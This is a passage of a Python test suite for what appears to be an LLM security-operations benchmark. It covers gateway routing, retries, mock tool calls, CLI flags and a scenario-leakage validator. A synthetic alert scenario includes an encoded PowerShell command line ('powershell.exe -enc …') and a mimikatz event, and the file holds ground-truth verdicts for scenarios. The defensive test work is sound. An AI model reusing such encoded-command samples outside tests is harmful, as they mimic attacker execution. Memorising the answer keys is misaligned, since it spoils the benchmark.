                        {"id": "t2", "type": "function", "function": {"name": "b", "arguments": "{}"}},
                    ],
                },
                {"role": "tool", "tool_call_id": "t1", "content": "res1"},
                {"role": "tool", "tool_call_id": "t2", "content": "res2"},
            ],
            None,
            None,
        )
        # Consecutive tool messages must be merged into a single Anthropic user message
        assert len(payload_multi_tool["messages"]) == 3
        assert payload_multi_tool["messages"][2]["role"] == "user"
        assert len(payload_multi_tool["messages"][2]["content"]) == 2

        # 2. Anthropic via CF GW BYOK uses native /anthropic/v1/messages (for prompt caching),
        #    non-Responses OpenAI uses /compat/chat/completions; neither sets Authorization
        byok_gw = GatewayClient(
            ProviderConfig(
                cloudflare_ai_gateway_url="https://gateway.ai.cloudflare.com/v1/acc/gw",
                cf_aig_auth_token="cf-tok",
            )
        )
        r_ant_byok = byok_gw._resolve_route(claude)
        assert r_ant_byok.url == "https://gateway.ai.cloudflare.com/v1/acc/gw/anthropic/v1/messages"
        assert r_ant_byok.protocol == "anthropic"
        assert r_ant_byok.wire_model == "claude-sonnet-5"
        assert r_ant_byok.headers["anthropic-version"] == ANTHROPIC_VERSION
        assert "Authorization" not in r_ant_byok.headers
        assert "x-api-key" not in r_ant_byok.headers
        assert payload_multi_tool["cache_control"] == {"type": "ephemeral"}

        gpt = _make_model(
            model_id="openai/gpt-5.6-sol",
            slug="gpt-5.6-sol",
            provider="openai",
            supports_temperature=False,
        )
        r_oai_byok = byok_gw._resolve_route(gpt)
        assert r_oai_byok.url == "https://gateway.ai.cloudflare.com/v1/acc/gw/compat/chat/completions"
        assert r_oai_byok.wire_model == "openai/gpt-5.6-sol"
        assert "Authorization" not in r_oai_byok.headers

        # 3. Direct OpenAI (no CF GW) strips prefix
        oai_direct_gw = GatewayClient(ProviderConfig(openai_api_key="oai-direct"))
        r_oai_direct = oai_direct_gw._resolve_route(gpt)
        assert r_oai_direct.url == "https://api.openai.com/v1/chat/completions"
        assert r_oai_direct.wire_model == "gpt-5.6-sol"
        assert r_oai_direct.headers["Authorization"] == "Bearer oai-direct"

        # 4. Timeout retry recovers cleanly
        calls = {"n": 0}

        def timeout_then_ok(request: httpx.Request) -> httpx.Response:
            calls["n"] += 1
            if calls["n"] == 1:
                raise httpx.ReadTimeout("simulated timeout")
            return httpx.Response(
                200,
                json={
                    "choices": [{"finish_reason": "stop", "message": {"content": "recovered"}}],
                    "usage": {"prompt_tokens": 5, "completion_tokens": 3},
                },
            )

        async with httpx.AsyncClient(transport=httpx.MockTransport(timeout_then_ok)) as hc:
            gw_retry = GatewayClient(
                ProviderConfig(openai_api_key="oai-direct"),
                max_retries=2,
                base_retry_delay=0.0,
                http_client=hc,
            )
            resp = await gw_retry.chat(gpt, [{"role": "user", "content": "ping"}])
            assert resp.content == "recovered"
            assert calls["n"] == 2

    async def test_mock_mode_deterministic_tool_calls_and_probe(self) -> None:
        gw = GatewayClient(ProviderConfig(), mock=True)
        model = _make_model()
        tools = [
            {
                "type": "function",
                "function": {"name": "search_npl", "parameters": {"type": "object", "properties": {}}},
            },
            {
                "type": "function",
                "function": {
                    "name": "submit_hunt_verdict",
                    "parameters": {"type": "object", "properties": {}},
                },
            },
        ]

        probe = await gw.probe_model(model)
        assert probe.reachable is True
        assert probe.http_status == 200

        # Turn 0: emits deterministic investigation tool call
        t0 = await gw.chat(
            model,
            [{"role": "user", "content": "Investigate TA0006 T1003.001 alert for jdoe"}],
            tools=tools,
        )
        assert len(t0.tool_calls) == 1
        assert t0.tool_calls[0].name == "search_npl"

        # Turn 1: after receiving tool output containing evt-001, cites real event ID via submit tool
        t1 = await gw.chat(
            model,
            [
                {"role": "user", "content": "Investigate TA0006 T1003.001 alert for jdoe"},
                t0.to_assistant_message(),
                {
                    "role": "tool",
                    "tool_call_id": t0.tool_calls[0].id,
                    "content": json.dumps({"rows": [{"id": "evt-001", "message": "mimikatz"}]}),
                },
            ],
            tools=tools,
        )
        assert len(t1.tool_calls) == 1
        assert t1.tool_calls[0].name == "submit_hunt_verdict"
        assert "evt-001" in t1.tool_calls[0].arguments["evidence_ids"]
        assert t1.tool_calls[0].arguments["tactic_id"] == "TA0006"


# ── 4. Registry & CLI Smoke Tests ───────────────────────────────────────────────


class TestCliAndRegistry:
    def test_models_yaml_loads_and_cli_parses_v2_flags(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        repo_root = Path(__file__).resolve().parent.parent
        models_yaml = repo_root / "models.yaml"
        reg = load_model_registry(models_yaml)
        assert reg.suite_version == "2027.01.v2"
        assert len(reg.models) >= 15

        enabled = _select_models(reg.models, None, include_disabled=False)
        all_models = _select_models(reg.models, None, include_disabled=True)
        assert 0 < len(enabled) <= len(all_models)
        # Verify disabled filtering explicitly using a synthetic disabled model
        disabled_copy = reg.models[0].model_copy(update={"slug": "synthetic-disabled", "enabled": False})
        mixed = [*reg.models, disabled_copy]
        assert len(_select_models(mixed, None, include_disabled=False)) == len(enabled)
        assert len(_select_models(mixed, None, include_disabled=True)) == len(all_models) + 1

        explicit_disabled = _select_models(mixed, "synthetic-disabled", include_disabled=False)
        assert [m.slug for m in explicit_disabled] == ["synthetic-disabled"]

        assert _select_tracks("baseline_triage,case_shadow,detection_engineering") == [
            TrackName.BASELINE_TRIAGE,
            TrackName.CASE_SHADOW,
            TrackName.DETECTION_ENGINEERING,
        ]
        assert TrackName.DETECTION_ENGINEERING in _select_tracks(None)

        assert _select_ablation_arms("all") == [
            AblationArm.RAW,
            AblationArm.OCSF,
            AblationArm.LEDGER,
            AblationArm.NANO_FULL,
        ]
        assert _select_ablation_arms("raw,nano_full") == [AblationArm.RAW, AblationArm.NANO_FULL]
        with pytest.raises(ValueError, match="Unknown ablation arm"):
            _select_ablation_arms("bogus_arm")

        # Default --scenarios-dir switches dynamically between scenarios_v2 and scenarios
        monkeypatch.chdir(tmp_path)
        assert _default_scenarios_dir() == "scenarios"
        (tmp_path / "scenarios_v2").mkdir()
        assert _default_scenarios_dir() == "scenarios_v2"

        parser = build_parser()
        ns = parser.parse_args(
            [
                "run",
                "--ablation",
                "all",
                "--trials",
                "3",
                "--retry-errors",
                "--suite-version",
                "2027.01.v2",
                "--scenarios-dir",
                "scenarios",
                "--tracks",
                "baseline_triage,autonomous_hunt,case_shadow,detection_engineering",
                "--new-models",
                "--auto-probe",
                "--mock",
                "--no-report",
            ]
        )
        assert ns.command == "run"
        assert ns.ablation == "all"
        assert ns.trials == 3
        assert ns.retry_errors is True
        assert ns.suite_version == "2027.01.v2"
        assert ns.scenarios_dir == "scenarios"
        assert ns.new_models is True
        assert ns.auto_probe is True
        assert ns.mock is True
        assert ns.no_report is True

        rc = cli_main(["list-models", "--models-file", str(models_yaml)])
        assert rc == 0

    def test_cli_report_strict_suite_no_cross_suite_fallback(self, tmp_path: Path) -> None:
        repo_root = Path(__file__).resolve().parent.parent
        models_yaml = repo_root / "models.yaml"
        v1_scenarios = repo_root / "scenarios"

        # Seed results ONLY in suite 2026.12.v1, then request report for 2027.01.v2
        cache = ResultCache(tmp_path / "results")
        model = _make_model()
        sc = _make_scenario()
        cache.put(_make_run_result(model, TrackName.BASELINE_TRIAGE, sc, "a" * 16, suite_version="2026.12.v1"))

        rc = cli_main(
            [
                "report",
                "--models-file",
                str(models_yaml),
                "--scenarios-dir",
                str(v1_scenarios),
                "--results-dir",
                str(tmp_path / "results"),
                "--report-dir",
                str(tmp_path / "report"),
                "--suite-version",
                "2027.01.v2",
            ]
        )
        # Must fail cleanly (return 1) instead of silently falling back to 2026.12.v1!
        assert rc == 1

    def test_cli_validate_invokes_leakage_checker_when_available(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import yaml

        from nano_bench.scenarios import loader as scenario_loader

        repo_root = Path(__file__).resolve().parent.parent
        models_yaml = repo_root / "models.yaml"
        v1_scenarios = repo_root / "scenarios"

        # 1. Real check_scenario_leakage catches known v1 leakage defects on scenarios/
        rc_v1 = cli_main(
            [
                "validate",
                "--models-file",
                str(models_yaml),
                "--scenarios-dir",
                str(v1_scenarios),
            ]
        )
        assert rc_v1 == 1

        # 2. Clean zero-leakage v2 TP + benign pair passes validate cleanly
        clean_dir = tmp_path / "clean_v2"
        clean_dir.mkdir()
        tp_clean = Scenario(
            id="sc_01jclean_tp",
            title="PowerShell Child Process Execution",
            tactic_id="TA0002",
            tactic_name="Execution",
            technique_ids=["T1059.001"],
            pair_id="pair_01jclean",
            archetype="multi_hop",
            difficulty="hard",
            description="Process activity on finance endpoint.",
            log_sources=["crowdstrike"],
            baseline_handoff=BaselineAnomalyPacket(
                baseline_id="BL-2027-01JCLEAN1",
                baseline_name="Child Process Cadence",
                entity_type="host",
                entity_value="wkst-fin-11",
                peer_group="finance_endpoints",
                window_start="2027-01-12T10:00:00Z",
                window_end="2027-01-12T11:00:00Z",
                observed_count=2,
                baseline_mean=0.4,
                baseline_stddev=0.5,
                z_score=3.2,
                history_days=30,
                novel_values=["powershell.exe"],
                prevalence_pct=2.1,
                summary="Observed 2 executions on wkst-fin-11.",
            ),
            hunt_brief=HuntBrief(
                hunt_id="HUNT-2027-01JCLEAN1",
                title="Script Interpreter Execution Review",
                hypothesis="Investigate recent powershell.exe process launches.",
                opening_query="",
                window_start="2027-01-12T10:00:00Z",
                window_end="2027-01-12T11:00:00Z",
                pivot_summary="",
            ),
            case_handoff=CaseHandoff(
                case_id="CASE-2027-01JCLEAN1",
                title="Script Interpreter Launch on wkst-fin-11",
                rule_name="Script Interpreter Execution",
                initial_severity="medium",
                entities=[{"type": "host", "value": "wkst-fin-11"}],
                trigger_summary="powershell.exe started on wkst-fin-11.",
                edr_context={"host": "wkst-fin-11", "sensor_status": "online", "isolated": False},
            ),
            events=[
                {
                    "id": "evt_01JCLEAN0000000000000001",
                    "timestamp": "2027-01-12T10:15:00Z",
                    "class_uid": 1007,
                    "category_uid": 1,
                    "activity_id": 1,
                    "status_id": 1,
                    "severity_id": 2,
                    "metadata.log_source": "crowdstrike",
                    "device.hostname": "wkst-fin-11",
                    "actor.user.name": "jdoe",
                    "process.name": "powershell.exe",
                    "process.cmd_line": "powershell.exe -enc SQBFAFgA",
                    "message": "Process launch observed on wkst-fin-11",
                }
            ],
            ground_truth=ScenarioGroundTruth(
                label=GroundTruthLabel.TRUE_POSITIVE,
                expected_baseline_decision=BaselineDecision.ESCALATE,
                expected_hunt_verdict="escalated",
                expected_case_disposition=CaseDisposition.TRUE_POSITIVE,
                expected_tactic_id="TA0002",
                expected_technique_ids=["T1059.001"],
                primary_entity="wkst-fin-11",
                required_evidence_ids=["evt_01JCLEAN0000000000000001"],
                allow_destructive_soar=True,
                rationale="Encoded PowerShell execution.",
            ),
        )
        bn_clean = tp_clean.model_copy(
            deep=True,
            update={
                "id": "sc_01jclean_bn",
                "archetype": "ticketless_benign",
                "events": [
                    {
                        "id": "evt_01JCLEAN0000000000000002",
                        "timestamp": "2027-01-12T10:16:00Z",
                        "class_uid": 1007,
                        "category_uid": 1,
                        "activity_id": 1,
                        "status_id": 1,
                        "severity_id": 2,
                        "metadata.log_source": "crowdstrike",
                        "device.hostname": "wkst-fin-12",
                        "actor.user.name": "svc-ops",
                        "process.name": "powershell.exe",
                        "process.cmd_line": "powershell.exe -File C:\\Ops\\sync.ps1",
                        "message": "Process launch observed on wkst-fin-12",
                    }
                ],
                "ground_truth": ScenarioGroundTruth(
                    label=GroundTruthLabel.BENIGN,
                    expected_baseline_decision=BaselineDecision.SUPPRESS,
                    expected_hunt_verdict="benign",
                    expected_case_disposition=CaseDisposition.BENIGN,
                    expected_tactic_id="TA0002",
                    expected_technique_ids=[],
                    primary_entity="wkst-fin-12",
                    required_evidence_ids=["evt_01JCLEAN0000000000000002"],
                    allow_destructive_soar=False,
                    rationale="Scheduled script execution.",
                ),
            },
        )
        (clean_dir / "tp.yaml").write_text(yaml.safe_dump(tp_clean.model_dump(mode="json")), encoding="utf-8")
        (clean_dir / "bn.yaml").write_text(yaml.safe_dump(bn_clean.model_dump(mode="json")), encoding="utf-8")

        rc_ok = cli_main(
            [
                "validate",
                "--models-file",
                str(models_yaml),
                "--scenarios-dir",
                str(clean_dir),
            ]
        )
        assert rc_ok == 0

        # 3. When check_scenario_leakage flags a violation on clean_dir, validate returns 1
        called: list[str] = []

        def fake_check_leakage(scenario: Scenario) -> list[str]:
            called.append(scenario.id)
            if len(called) == 1:
                return ["label substring leaked in event ID"]
            return []

        monkeypatch.setattr(scenario_loader, "check_scenario_leakage", fake_check_leakage, raising=False)
        rc_fail = cli_main(
            [
                "validate",
                "--models-file",
                str(models_yaml),
                "--scenarios-dir",
                str(clean_dir),
            ]
        )
        assert rc_fail == 1
        assert len(called) == 2
